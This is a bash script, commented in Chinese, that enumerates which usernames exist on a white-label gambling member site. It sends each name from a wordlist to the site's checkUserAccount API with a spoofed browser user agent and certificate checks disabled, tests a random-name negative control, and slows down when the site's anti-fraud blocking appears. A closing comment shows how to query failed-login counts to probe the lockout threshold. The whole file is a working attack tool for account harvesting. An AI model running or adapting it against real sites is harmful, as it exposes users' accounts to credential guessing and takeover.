#!/usr/bin/env bash
# lw236 系白标博彩会员站 账号存在性枚举
# 用法: bash lw236_check_user_account_enum.sh https://<TARGET> names.txt [sleep秒=0.8]
# 判据: data.result == "1" 存在; == "0" 不存在; code != "10000" 视为异常(停/降速)
set -u
BASE="${1:?usage: $0 https://<target> names.txt [sleep]}"
LIST="${2:?need names file}"
SLP="${3:-0.8}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

check() {
  local n="$1"
  # 三个字段同值，避免服务端读哪个字段造成的误判
  curl -sk -X POST "$BASE/api/user/checkUserAccount" \
    -H 'Content-Type: application/json' -A "$UA" \
    --data-binary "{\"account\":\"$n\",\"loginName\":\"$n\",\"username\":\"$n\"}"
}

errnum() {
  local n="$1"
  curl -sk -X POST "$BASE/api/user/getLoginErrorNum" \
    -H 'Content-Type: application/json' -A "$UA" \
    --data-binary "{\"account\":\"$n\",\"loginName\":\"$n\",\"username\":\"$n\"}"
}

# 0) 阴性对照：随机串必须返回 result=0，否则 oracle 不可用
probe="zz$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
echo "[*] negative control: $probe"
echo "    $(check "$probe")"

# 1) 逐条枚举
while IFS= read -r name; do
  [ -z "$name" ] && continue
  name=$(printf '%s' "$name" | tr -d '\r')
  resp=$(check "$name")
  result=$(printf '%s' "$resp" | sed -n 's/.*"result":"\([0-9-]*\)".*/\1/p')
  code=$(printf '%s' "$resp" | sed -n 's/.*"code":"\([^"]*\)".*/\1/p')
  if [ "$result" = "1" ]; then
    echo "[+] EXISTS   $name  ($resp)"
  elif [ "$result" = "0" ]; then
    echo "[-] absent   $name"
  else
    echo "[!] UNKNOWN  $name  ($resp)  # code=$code 非 10000：被封/风控/字段不匹配，停手排查"
    sleep 3
  fi
  sleep "$SLP"
done < "$LIST"

# 2) 对确认存在的账号读失败次数（锁定阈值探测），示例:
#    errnum "<existed_account>"